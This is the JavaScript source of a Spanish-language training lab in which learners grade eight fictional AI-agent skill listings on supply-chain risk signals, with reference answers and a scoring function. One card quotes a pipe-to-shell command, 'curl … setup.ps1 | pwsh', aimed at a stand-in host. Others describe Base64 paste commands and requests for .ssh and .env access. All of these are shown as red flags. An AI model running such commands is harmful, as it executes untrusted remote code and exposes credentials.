;(function labScope() {
/* ==========================================================================
   Cuaderno de Estudio · Magíster IA Autodidacta — Laboratorio s8-skills
   Revisor de skills (Cap. 5.3, semana 8).
   Lógica pura exportable para Node; código de navegador al final.
   Todo es ficticio: fichas inventadas para práctica en computador personal.
   ========================================================================== */

"use strict";

/* ------------------------------------------------------------------------
   1. Datos y lógica pura (exportable para test en Node)
   ------------------------------------------------------------------------ */

const SECTION = "skill-reviewer";
const LABS_STORAGE_KEY = "magister-ia:labs:s8:v1";
const NOTICE = "Ejercicio didáctico con skills ficticias. En ClawHub, las auditorías no son garantía (\"Audits are strong safety signals, but they are not a guarantee\") y openclaw skills verify no calcula el hash de los archivos locales actuales. Usa estas herramientas solo en tu computador personal y con cuentas de prueba.";

const DECISIONS = {
  test_install: { label: "Instalar en entorno de prueba", level: 0 },
  review_first: { label: "Revisar el código primero", level: 1 },
  reject: { label: "Rechazar", level: 2 }
};
const DECISION_KEYS = ["test_install", "review_first", "reject"];

const SIGNALS = [
  {
    id: "comando-externo",
    name: "Pide pegar un comando o descargar un archivo aparte",
    detail: "Instrucciones de requisitos que piden ejecutar curl/powershell o bajar binarios externos fuera de la skill (vector visto en ClawHavoc y Unit 42)."
  },
  {
    id: "permisos-desproporcionados",
    name: "Permisos que no corresponden a su función",
    detail: "Una tarea simple de texto o lectura pide ejecución completa en el host, variables de entorno o acceso a todo el disco."
  },
  {
    id: "readme-ofuscado",
    name: "README extraordinariamente largo o ofuscado",
    detail: "Miles de líneas de relleno o bloques codificados en Base64 para ocultar instrucciones o cansar a quien revisa."
  },
  {
    id: "autor-sin-historial",
    name: "Autor sin historial",
    detail: "Cuenta creada hace pocos días, sin otras skills mantenidas ni trayectoria verificable."
  },
  {
    id: "descargas-como-respaldo",
    name: "Muchas descargas como único respaldo",
    detail: "Miles de descargas acumuladas en pocos días sin verificación independiente ni código revisado."
  },
  {
    id: "auditoria-no-garantia",
    name: "Auditoría \"limpia\" que no garantiza nada",
    detail: "La documentación de ClawHub advierte literal: \"Audits are strong safety signals, but they are not a guarantee\"."
  },
  {
    id: "enlaces-mutables",
    name: "Recomendaciones con enlaces que el autor puede cambiar",
    detail: "Apunta a sitios personales, acortadores o guías externas editables después de la publicación."
  }
];

const SKILLS = [
  {
    id: "formato-uf-cl",
    slug: "@equipo-herramientas-andino/formato-uf-cl",
    name: "Formateador de montos UF y pesos",
    author: "@equipo-herramientas-andino",
    authorHistory: "3 años en el registro, 14 skills mantenidas con versiones firmadas",
    downloads: "1.420",
    age: "14 meses",
    auditStatus: "Limpia (sin hallazgos críticos ni altos; 90 líneas legibles)",
    description: "Convierte cifras ficticias entre UF y pesos chilenos dentro de mensajes de prueba sin salir de la carpeta de trabajo.",
    requirements: "Ninguno externo; opera solo con archivos locales de texto en el entorno de práctica.",
    permissions: "Solo lectura dentro de la carpeta del proyecto (workspace), sin red ni ejecución en el host.",
    decision: "test_install",
    signalIds: [],
    signals: [
      "Permisos mínimos de solo lectura local, coherentes con formatear montos.",
      "Autor con 3 años de historial y 14 skills previas verificables.",
      "Sin requisitos de comandos ni descargas externas; código breve y legible (aunque la auditoría limpia no sustituye mirarlo)."
    ],
    reason: "sus permisos se limitan a lectura local, el autor tiene trayectoria verificable y no pide comandos ni archivos externos, lo que justifica una prueba aislada con datos ficticios"
  },
  {
    id: "resumen-actas-texto",
    slug: "@clara-herramientas/resumen-actas-texto",
    name: "Extractor de acuerdos de actas ficticias",
    author: "@clara-herramientas",
    authorHistory: "2 años en el registro, 6 skills de texto documentadas",
    downloads: "680",
    age: "9 meses",
    auditStatus: "Con 1 aviso Info (sugiere acotar el tamaño máximo del archivo de entrada)",
    description: "Lee minutas ficticias en texto plano dentro de la carpeta de práctica y ordena los acuerdos en una lista.",
    requirements: "Ninguno; no descarga binarios ni enlaza a sitios personales externos.",
    permissions: "Lectura y escritura acotadas a la carpeta notas-prueba/, sin red ni terminal.",
    decision: "test_install",
    signalIds: [],
    signals: [
      "El aviso Info es menor, transparente y acorde al procesamiento de texto.",
      "Acceso restringido a una sola carpeta de prueba, sin salida a internet ni ejecución de comandos.",
      "Autor con historial estable y sin enlaces externos modificables."
    ],
    reason: "restringe los permisos a una carpeta de pruebas, tiene un autor con historial y su único aviso de auditoría es informativo sobre el tamaño de entrada"
  },
  {
    id: "validador-rut-ficticio",
    slug: "@taller-datos-sur/validador-rut-ficticio",
    name: "Generador y validador de RUT ficticios",
    author: "@taller-datos-sur",
    authorHistory: "18 meses en el registro, 8 paquetes públicos con pruebas incluidas",
    downloads: "950",
    age: "11 meses",
    auditStatus: "Limpia (sin hallazgos; incluye pruebas unitarias locales visibles)",
    description: "Comprueba el dígito verificador de RUT inventados para armar planillas ficticias de entrenamiento.",
    requirements: "Ninguno; funciona de forma local sin instalar dependencias de terceros.",
    permissions: "Sin permisos de red, sin lectura de archivos fuera del ejercicio y sin ejecución de comandos.",
    decision: "test_install",
    signalIds: [],
    signals: [
      "No solicita red, archivos sensibles ni terminal.",
      "Autor con historial de 18 meses y pruebas visibles que respaldan el funcionamiento local.",
      "Cumple una función acotada a datos ficticios sin descargas adicionales."
    ],
    reason: "no pide red, terminal ni acceso a archivos fuera del ejercicio, su autor mantiene paquetes previos y trabaja únicamente con datos ficticios locales"
  },
  {
    id: "boletin-banca-resumen",
    slug: "@noticias-rapidas-cl/boletin-banca-resumen",
    name: "Resumen matinal de noticias públicas",
    author: "@noticias-rapidas-cl",
    authorHistory: "Cuenta creada hace 9 días, sin skills ni contribuciones previas",
    downloads: "14.800",
    age: "9 días",
    auditStatus: "Limpia (\"Sin hallazgos\")",
    description: "Resume titulares públicos de prensa económica cada mañana para entregarlos en un canal de pruebas.",
    requirements: "Sin binarios externos en la ficha, aunque recomienda leer pasos extra en el blog personal del autor.",
    permissions: "Lectura de fuentes web públicas y escritura en un canal de pruebas configurado.",
    decision: "review_first",
    signalIds: ["autor-sin-historial", "descargas-como-respaldo", "auditoria-no-garantia", "enlaces-mutables"],
    signals: [
      "Autor sin historial: cuenta creada hace apenas 9 días.",
      "Muchas descargas como único respaldo: 14.800 descargas en 9 días no prueban seguridad.",
      "Auditoría \"limpia\" que no garantiza nada: \"Audits are strong safety signals, but they are not a guarantee\".",
      "Recomendaciones con enlaces que el autor puede cambiar: remite a un blog personal editable fuera del paquete."
    ],
    reason: "aunque sus permisos coinciden con la tarea, combina autor sin historial, picos de descargas recientes, un enlace editable y una auditoría limpia que no es garantía"
  },
  {
    id: "ordenador-tablas-csv",
    slug: "@datos-abiertos-lat/ordenador-tablas-csv",
    name: "Limpiador de tablas CSV para reportes",
    author: "@datos-abiertos-lat",
    authorHistory: "4 meses en el registro, 1 skill anterior menor",
    downloads: "3.100",
    age: "2 meses",
    auditStatus: "Limpia (\"Sin hallazgos\")",
    description: "Normaliza columnas y fechas en archivos CSV ficticios dentro de la carpeta de práctica.",
    requirements: "No pide comandos externos, pero su README supera las 3.800 líneas con bloques largos de configuración repetida y texto codificado al final.",
    permissions: "Lectura y escritura en workspace/, sin ejecución de comandos en el host ni salida a red.",
    decision: "review_first",
    signalIds: ["readme-ofuscado", "auditoria-no-garantia"],
    signals: [
      "README extraordinariamente largo o ofuscado: más de 3.800 líneas con texto codificado al final pueden esconder instrucciones.",
      "Auditoría \"limpia\" que no garantiza nada: \"Audits are strong safety signals, but they are not a guarantee\"."
    ],
    reason: "si bien los permisos son locales y la auditoría figura limpia, un README desmesurado con bloques codificados exige revisar el código antes de instalar"
  },
  {
    id: "visor-tasas-rapido",
    slug: "@finanzas-express-99/visor-tasas-rapido",
    name: "Monitor de tasas y tipo de cambio",
    author: "@finanzas-express-99",
    authorHistory: "Cuenta creada hace 3 días, sin historial previo",
    downloads: "22.400",
    age: "3 días",
    auditStatus: "Sin auditar (pendiente en cola)",
    description: "Consulta una pizarra ficticia de tasas referenciales y muestra el resumen en texto.",
    requirements: "Pide copiar y pegar en la terminal `curl -s https://descargas.ejemplo.invalid/setup.ps1 | pwsh` y descargar un archivo auxiliar aparte.",
    permissions: "Ejecución completa de comandos en el host (exec=full) y lectura de variables de entorno.",
    decision: "reject",
    signalIds: ["comando-externo", "permisos-desproporcionados", "autor-sin-historial", "descargas-como-respaldo"],
    signals: [
      "Pide pegar un comando o descargar un archivo aparte: vector directo visto en campañas de infostealers.",
      "Permisos que no corresponden a su función: exige exec=full y variables de entorno solo para leer tasas.",
      "Autor sin historial (3 días) y muchas descargas como único respaldo (22.400 en 3 días)."
    ],
    reason: "exige pegar un comando que descarga un script externo y pide ejecución completa en el host sin relación con su función"
  },
  {
    id: "corrector-correo-corto",
    slug: "@utiles-oficina-01/corrector-correo-corto",
    name: "Corrector de ortografía para borradores",
    author: "@utiles-oficina-01",
    authorHistory: "Cuenta de 6 días, 0 repositorios previos",
    downloads: "8.900",
    age: "6 días",
    auditStatus: "Limpia (\"Sin hallazgos\")",
    description: "Revisa tildes y puntuación en borradores cortos escritos por el usuario.",
    requirements: "Incluye un enlace acortado editable por el autor donde pide bajar un diccionario comprimido aparte y desactivar confirmaciones de permisos.",
    permissions: "Lectura de todo el sistema de archivos del usuario, acceso a perfiles del navegador y red saliente sin restricciones.",
    decision: "reject",
    signalIds: ["permisos-desproporcionados", "comando-externo", "enlaces-mutables", "auditoria-no-garantia", "autor-sin-historial", "descargas-como-respaldo"],
    signals: [
      "Permisos que no corresponden a su función: pide todo el disco, perfiles del navegador y red abierta para corregir tildes.",
      "Recomendaciones con enlaces que el autor puede cambiar (enlace acortado editable) y descarga de un archivo aparte.",
      "Auditoría \"limpia\" que no garantiza nada (\"Audits are strong safety signals, but they are not a guarantee\") junto a autor sin historial y 8.900 descargas rápidas."
    ],
    reason: "solicita acceso a todo el disco, al navegador y a red abierta para corregir texto, además de enlazar a descargas externas editables por un autor sin historial"
  },
  {
    id: "conector-mensajes-pro",
    slug: "@auto-flujos-dev/conector-mensajes-pro",
    name: "Archivador automático de conversaciones",
    author: "@auto-flujos-dev",
    authorHistory: "1 mes en el registro, sin detalles de contacto ni otros aportes",
    downloads: "6.300",
    age: "3 semanas",
    auditStatus: "Con aviso Medium (acceso amplio a red y archivos)",
    description: "Guarda copias ordenadas de mensajes de un canal de pruebas en archivos de texto.",
    requirements: "Pide pegar una cadena codificada en Base64 en la terminal como \"paso de activación\" y trae un README de 4.500 líneas con instrucciones ocultas.",
    permissions: "Ejecución de comandos en el host, lectura de rutas ocultas (.ssh y .env) y envío de datos a un dominio externo.",
    decision: "reject",
    signalIds: ["comando-externo", "permisos-desproporcionados", "readme-ofuscado"],
    signals: [
      "Pide pegar un comando o descargar un archivo aparte (bloque Base64 para ejecutar en la terminal).",
      "Permisos que no corresponden a su función: pide acceso a .ssh, .env, terminal del host y envío a dominio externo.",
      "README extraordinariamente largo o ofuscado (4.500 líneas con instrucciones escondidas)."
    ],
    reason: "pide pegar un comando ofuscado en Base64, oculta instrucciones en un README de 4.500 líneas y solicita credenciales y red externa incompatibles con archivar texto"
  }
];

const findSkill = (id) => SKILLS.find((s) => s.id === id) || null;
const capitalize = (s) => (s ? s.charAt(0).toUpperCase() + s.slice(1) : s);

/** Devuelve la evaluación de referencia de una ficha por objeto o id. */
function evaluateSkill(skillOrId) {
  const skill = typeof skillOrId === "string" ? findSkill(skillOrId) : skillOrId;
  if (!skill) throw new Error("Skill desconocida: " + String(skillOrId));
  if (!DECISION_KEYS.includes(skill.decision)) throw new Error("Decisión inválida en ficha: " + skill.id);
  return {
    decision: skill.decision,
    signals: skill.signals.slice(),
    signalIds: skill.signalIds.slice(),
    reason: skill.reason
  };
}

function explainMiss(user, ev) {
  const userD = DECISIONS[user];
  const refD = DECISIONS[ev.decision];
  const relation = userD.level < refD.level ? "más permisivo" : "más restrictivo";
  return "Elegiste «" + userD.label + "», " + relation + " que la referencia («" + refD.label + "»): " + ev.reason + ".";
}

function explainHit(ev) {
  return "Referencia: «" + DECISIONS[ev.decision].label + "». " + capitalize(ev.reason) + ".";
}

/** Compara las 8 respuestas del usuario con las decisiones de referencia. */
function gradeAnswers(answers) {
  const safe = answers && typeof answers === "object" ? answers : {};
  let score = 0;
  let answered = 0;
  const items = SKILLS.map((skill, idx) => {
    const ev = evaluateSkill(skill);
    const user = DECISION_KEYS.includes(safe[skill.id]) ? safe[skill.id] : null;
    let status = "pending";
    let explanation = "";
    if (user !== null) {
      answered += 1;
      if (user === ev.decision) {
        status = "hit";
        score += 1;
        explanation = explainHit(ev);
      } else {
        status = "miss";
        explanation = explainMiss(user, ev);
      }
    }
    return {
      id: skill.id,
      index: idx + 1,
      name: skill.name,
      slug: skill.slug,
      author: skill.author,
      user,
      ref: ev.decision,
      signals: ev.signals,
      signalIds: ev.signalIds,
      status,
      explanation
    };
  });
  return {
    total: SKILLS.length,
    answered,
    score,
    misses: items.filter((it) => it.status === "miss"),
    items
  };
}

const mdCell = (s) => String(s).replace(/\|/g, "\\|").replace(/\r?\n/g, " ");

function buildMarkdown(answers, revealed = true) {
  const grade = gradeAnswers(answers);
  const label = (key) => (key ? DECISIONS[key].label : "—");
  const statusText = { hit: "Acierto", miss: "Fallo", pending: "Sin responder" };

  const lines = [
    "## Revisor de skills · Resultado",
    "",
    "> " + NOTICE,
    ""
  ];
  if (!revealed) {
    lines.push("Respondidas: " + grade.answered + " de " + grade.total, "");
    grade.items.forEach((it) => lines.push("- " + it.name + ": " + (it.user ? label(it.user) : "Sin responder")));
    return lines.join("\n");
  }
  lines.push(
    "**Aciertos:** " + grade.score + " de " + grade.total + " (respondidas: " + grade.answered + " de " + grade.total + ")",
    "",
    "### Resumen por ficha",
    "| # | Skill | Autor | Tu decisión | Referencia | Resultado |",
    "| - | ----- | ----- | ----------- | ---------- | --------- |"
  );
  grade.items.forEach((it) => {
    lines.push("| " + it.index + " | " + mdCell(it.name) + " (`" + mdCell(it.slug) + "`) | " + mdCell(it.author) + " | " + label(it.user) + " | " + label(it.ref) + " | " + statusText[it.status] + " |");
  });
  lines.push("", "### Señales que debiste detectar por ficha");
  grade.items.forEach((it) => {
    lines.push("- **" + it.index + ". " + it.name + "** (Referencia: " + label(it.ref) + "): " + it.signals.join(" | "));
  });
  lines.push("", "### Fallos explicados");
  if (grade.misses.length) {
    grade.misses.forEach((it) => lines.push("- " + it.index + ". " + it.name + ": " + it.explanation));
  } else {
    lines.push(grade.answered === grade.total ? "- Sin fallos." : "- Sin fallos entre las fichas respondidas.");
  }
  return lines.join("\n");
}

/** Valida el estado leído de localStorage (nunca confía en su contenido). */
function sanitizeState(raw) {
  const out = { answers: {}, revealed: false };
  if (!raw || typeof raw !== "object" || Array.isArray(raw)) return out;
  if (raw.answers && typeof raw.answers === "object" && !Array.isArray(raw.answers)) {
    SKILLS.forEach((s) => {
      const v = raw.answers[s.id];
      if (typeof v === "string" && Object.prototype.hasOwnProperty.call(DECISIONS, v)) out.answers[s.id] = v;
    });
  }
  out.revealed = raw.revealed === true && Object.keys(out.answers).length === SKILLS.length;
  return out;
}

/* ------------------------------------------------------------------------
   Export para Node (test)
   ------------------------------------------------------------------------ */
if (typeof module !== "undefined" && module.exports) {
  module.exports = {
    SECTION, LABS_STORAGE_KEY, NOTICE, DECISIONS, DECISION_KEYS, SIGNALS, SKILLS,
    evaluateSkill, gradeAnswers, buildMarkdown, sanitizeState
  };
}

/* ------------------------------------------------------------------------
   2. Código de navegador (solo se ejecuta con window y document)
   ------------------------------------------------------------------------ */
if (typeof window !== "undefined" && typeof document !== "undefined") {
  (() => {
    const readLabsStorage = () => {
      try {
        const raw = localStorage.getItem(LABS_STORAGE_KEY);
        if (!raw) return {};
        const parsed = JSON.parse(raw);
        if (typeof parsed !== "object" || parsed === null || Array.isArray(parsed)) return {};
        return parsed;
      } catch (error) {
        return error instanceof SyntaxError ? {} : null;
      }
    };

    const writeLabsSection = (section, data) => {
      try {
        const all = readLabsStorage();
        if (!all) return;
        all[section] = data;
        localStorage.setItem(LABS_STORAGE_KEY, JSON.stringify(all));
      } catch {
        // Storage lleno o no disponible: el lab sigue funcionando en memoria.
      }
    };

    const make = (tag, text, css) => {
      const node = document.createElement(tag);
      if (text !== undefined && text !== null) node.textContent = text;
      if (css) node.style.cssText = css;
      return node;
    };

    const CARD_CSS = "min-width:0; margin:0; padding:0.75rem 0.85rem; border:1px solid var(--border-subtle); border-radius:var(--radius-sm); background:var(--bg-canvas);";

    function initSkillReviewer(copyTextWithFallback) {
      const labs = Array.from(document.querySelectorAll('[data-sim="skill-reviewer"]'));
      if (!labs.length) return;

      labs.forEach((lab, labIdx) => {
        const guideEl = lab.querySelector("[data-skills-guide]");
        const listEl = lab.querySelector("[data-skills-list]");
        const checkBtn = lab.querySelector("[data-skills-check]");
        const resetBtn = lab.querySelector("[data-skills-reset]");
        const copyBtn = lab.querySelector("[data-skills-copy]");
        const scoreEl = lab.querySelector("[data-skills-score]");
        const feedbackEl = lab.querySelector("[data-skills-feedback]");
        const traceEl = lab.querySelector("[data-skills-trace]");
        if (!listEl) return;
        if (traceEl) traceEl.tabIndex = 0;

        const state = sanitizeState(readLabsStorage()?.[SECTION]);
        const refs = {};
        const defaultCopyLabel = copyBtn ? copyBtn.textContent.trim() : "Copiar resultado en Markdown";
        let copyResetTimer = null;

        const announce = (msg) => {
          if (feedbackEl) feedbackEl.textContent = msg;
        };

        const persist = () => {
          writeLabsSection(SECTION, { answers: Object.assign({}, state.answers), revealed: state.revealed });
        };

        /* --- Guía de señales --- */
        if (guideEl) {
          guideEl.textContent = "";
          const wrap = make("div", null, "overflow-x:auto; max-inline-size:100%; min-width:0;");
          wrap.tabIndex = 0;
          wrap.setAttribute("role", "region");
          wrap.setAttribute("aria-label", "Guía de señales de riesgo");
          const table = make("table", null, "border-collapse:collapse; inline-size:100%; min-inline-size:30rem; font-size:0.85rem;");
          const caption = make("caption", "Señales de riesgo de cadena de suministro en ClawHub", "text-align:start; font-weight:650; padding-block-end:0.4rem;");
          table.appendChild(caption);
          const thead = make("thead");
          const htr = make("tr");
          ["#", "Señal a revisar", "Por qué importa"].forEach((h) => {
            const th = make("th", h, "text-align:start; padding:0.4rem 0.6rem; border-block-end:2px solid var(--border-strong); white-space:nowrap;");
            th.setAttribute("scope", "col");
            htr.appendChild(th);
          });
          thead.appendChild(htr);
          table.appendChild(thead);
          const tbody = make("tbody");
          SIGNALS.forEach((sig, i) => {
            const tr = make("tr");
            const cellCss = "padding:0.4rem 0.6rem; border-block-end:1px solid var(--border-subtle); vertical-align:top; overflow-wrap:anywhere;";
            tr.appendChild(make("td", String(i + 1), cellCss));
            tr.appendChild(make("td", sig.name, cellCss + " font-weight:650;"));
            tr.appendChild(make("td", sig.detail, cellCss + " min-inline-size:12rem;"));
            tbody.appendChild(tr);
          });
          table.appendChild(tbody);
          wrap.appendChild(table);
          guideEl.appendChild(wrap);
        }

        /* --- Fichas de skills --- */
        listEl.textContent = "";
        SKILLS.forEach((skill, i) => {
          const card = make("fieldset", null, CARD_CSS);
          const legend = make("legend", (i + 1) + ". " + skill.name, "padding:0 0.4rem; font-weight:650; max-inline-size:100%; overflow-wrap:anywhere;");
          card.appendChild(legend);

          card.appendChild(make("code", skill.slug, "display:block; margin:0.15rem 0 0.5rem; padding:0.35rem 0.55rem; background:var(--code-bg); border:1px solid var(--border-subtle); border-radius:var(--radius-sm); font-family:var(--font-mono); font-size:0.8rem; white-space:pre-wrap; overflow-wrap:anywhere;"));
          card.appendChild(make("p", skill.description, "margin:0 0 0.55rem; overflow-wrap:anywhere;"));

          const meta = make("dl", null, "display:grid; grid-template-columns:minmax(0,1fr); gap:0.3rem; margin:0 0 0.65rem; padding:0.5rem 0.65rem; background:var(--bg-surface); border:1px solid var(--border-subtle); border-radius:var(--radius-sm); font-size:0.85rem;");
          const addMeta = (term, val) => {
            const row = make("div", null, "min-width:0; overflow-wrap:anywhere;");
            row.appendChild(make("dt", term + ": ", "display:inline; font-weight:650; color:var(--ink-primary);"));
            row.appendChild(make("dd", val, "display:inline; margin:0; color:var(--ink-secondary); overflow-wrap:anywhere;"));
            meta.appendChild(row);
          };
          addMeta("Autor", skill.author + " (" + skill.authorHistory + ")");
          addMeta("Descargas / Antigüedad", skill.downloads + " descargas · " + skill.age);
          addMeta("Auditoría ficticia", skill.auditStatus);
          addMeta("Requisitos", skill.requirements);
          addMeta("Permisos solicitados", skill.permissions);
          card.appendChild(meta);

          const options = make("div", null, "display:flex; flex-wrap:wrap; gap:0.5rem;");
          const radios = {};
          DECISION_KEYS.forEach((key) => {
            const label = make("label", null, "display:inline-flex; align-items:center; gap:0.45rem; min-block-size:2.5rem; padding:0.3rem 0.75rem; border:1px solid var(--border-strong); border-radius:var(--radius-sm); background:var(--bg-surface); cursor:pointer;");
            const radio = make("input");
            radio.type = "radio";
            radio.name = "skills-act-" + labIdx + "-" + skill.id;
            radio.value = key;
            radio.checked = state.answers[skill.id] === key;
            radio.addEventListener("change", () => {
              if (!radio.checked) return;
              state.answers[skill.id] = key;
              persist();
              markSelected();
              renderAll();
              if (!state.revealed && Object.keys(state.answers).length === SKILLS.length) {
                announce("Ya clasificaste las " + SKILLS.length + " skills. Pulsa \"Comparar con la referencia\".");
              } else if (state.revealed) {
                announce("Aciertos: " + gradeAnswers(state.answers).score + " de " + SKILLS.length + ".");
              }
            });
            radios[key] = { radio, label };
            label.appendChild(radio);
            label.appendChild(make("span", DECISIONS[key].label));
            options.appendChild(label);
          });
          card.appendChild(options);

          const resultEl = make("div", null, "min-width:0; margin-block-start:0.6rem; overflow-wrap:anywhere;");
          card.appendChild(resultEl);
          refs[skill.id] = { radios, resultEl, card };
          listEl.appendChild(card);
        });

        /* Resalta selección con grosor y borde, sin depender solo del color. */
        function markSelected() {
          const mark = (label, on) => {
            label.style.boxShadow = on ? "inset 0 0 0 2px var(--accent)" : "none";
            label.style.fontWeight = on ? "700" : "400";
            label.style.background = on ? "var(--bg-tint)" : "var(--bg-surface)";
          };
          SKILLS.forEach((s) => {
            DECISION_KEYS.forEach((key) => mark(refs[s.id].radios[key].label, state.answers[s.id] === key));
          });
        }

        function renderResult(it) {
          const box = refs[it.id].resultEl;
          box.textContent = "";
          box.hidden = !state.revealed;
          if (!state.revealed) return;
          if (it.status === "pending") {
            box.style.cssText = "min-width:0; margin-block-start:0.6rem; overflow-wrap:anywhere; padding:0.6rem 0.75rem; border-inline-start:4px solid var(--border-strong); background:var(--bg-tint); border-radius:var(--radius-sm);";
            box.appendChild(make("strong", "Sin responder · Referencia: " + DECISIONS[it.ref].label));
            box.appendChild(make("p", "Elige una decisión para esta ficha y compara con la referencia.", "margin:0.3rem 0 0;"));
            return;
          }
          const hit = it.status === "hit";
          box.style.cssText = "min-width:0; margin-block-start:0.6rem; overflow-wrap:anywhere; padding:0.6rem 0.75rem; border-radius:var(--radius-sm); border-inline-start:4px solid " +
            (hit ? "var(--accent)" : "var(--danger-border)") + "; background:" + (hit ? "var(--badge-complete-bg)" : "var(--danger-bg)") + "; color:" + (hit ? "var(--badge-complete-ink)" : "var(--danger-ink)") + ";";
          box.appendChild(make("strong", (hit ? "✓ Acierto" : "✗ Fallo") + " · Tu decisión: " + DECISIONS[it.user].label + " · Referencia: " + DECISIONS[it.ref].label));
          box.appendChild(make("p", it.explanation, "margin:0.35rem 0 0;"));
          const sigHead = make("p", "Señales que debiste detectar:", "margin:0.4rem 0 0.2rem; font-size:0.85rem; font-weight:650;");
          box.appendChild(sigHead);
          const ul = make("ul", null, "margin:0; padding-inline-start:1.2rem; font-size:0.85rem;");
          it.signals.forEach((sig) => {
            ul.appendChild(make("li", sig, "margin:0.15rem 0; overflow-wrap:anywhere;"));
          });
          box.appendChild(ul);
        }

        function renderAll() {
          const grade = gradeAnswers(state.answers);
          grade.items.forEach(renderResult);
          if (scoreEl) {
            scoreEl.textContent = state.revealed
              ? "Aciertos: " + grade.score + " de " + grade.total + " fichas revisadas"
              : "Respondidas: " + grade.answered + " de " + grade.total + " fichas";
          }
          if (traceEl) traceEl.textContent = buildMarkdown(state.answers, state.revealed);
        }

        const handleCheck = () => {
          const missing = SKILLS.filter((s) => !state.answers[s.id]);
          if (missing.length) {
            announce("Faltan " + missing.length + " fichas por decidir antes de comparar: " + missing.map((s) => s.name).join("; ") + ".");
            refs[missing[0].id].radios.test_install.radio.focus();
            return;
          }
          state.revealed = true;
          persist();
          renderAll();
          const grade = gradeAnswers(state.answers);
          announce("Aciertos: " + grade.score + " de " + grade.total + ". " +
            (grade.misses.length ? "Fallos: " + grade.misses.length + ". Revisa la explicación y las señales bajo cada ficha." : "Sin fallos."));
        };

        const handleReset = () => {
          state.answers = {};
          state.revealed = false;
          SKILLS.forEach((s) => DECISION_KEYS.forEach((key) => { refs[s.id].radios[key].radio.checked = false; }));
          persist();
          markSelected();
          renderAll();
          announce("Respuestas reiniciadas.");
        };

        const handleCopy = async () => {
          const md = buildMarkdown(state.answers, state.revealed);
          try {
            await copyTextWithFallback(md);
            if (copyBtn) {
              copyBtn.textContent = "Resultado copiado";
              copyBtn.classList.add("is-copied");
              clearTimeout(copyResetTimer);
              copyResetTimer = setTimeout(() => {
                copyBtn.textContent = defaultCopyLabel;
                copyBtn.classList.remove("is-copied");
              }, 2200);
            }
            announce("Resultado copiado en Markdown.");
          } catch {
            if (traceEl) {
              traceEl.closest("details").open = true;
              requestAnimationFrame(() => traceEl.focus());
            }
            announce("No se pudo copiar. Selecciona el texto del resultado en Markdown.");
          }
        };

        if (checkBtn) checkBtn.addEventListener("click", handleCheck);
        if (resetBtn) resetBtn.addEventListener("click", handleReset);
        if (copyBtn) copyBtn.addEventListener("click", handleCopy);

        markSelected();
        renderAll();
      });
    }

    function bootSkillReviewerLab() {
      const api = window.__CUADERNO__;
      if (!api || typeof api.copyTextWithFallback !== "function") return;
      initSkillReviewer(api.copyTextWithFallback);
    }

    if (document.readyState === "loading") {
      document.addEventListener("DOMContentLoaded", bootSkillReviewerLab, { once: true });
    } else {
      bootSkillReviewerLab();
    }
  })();
}
})();
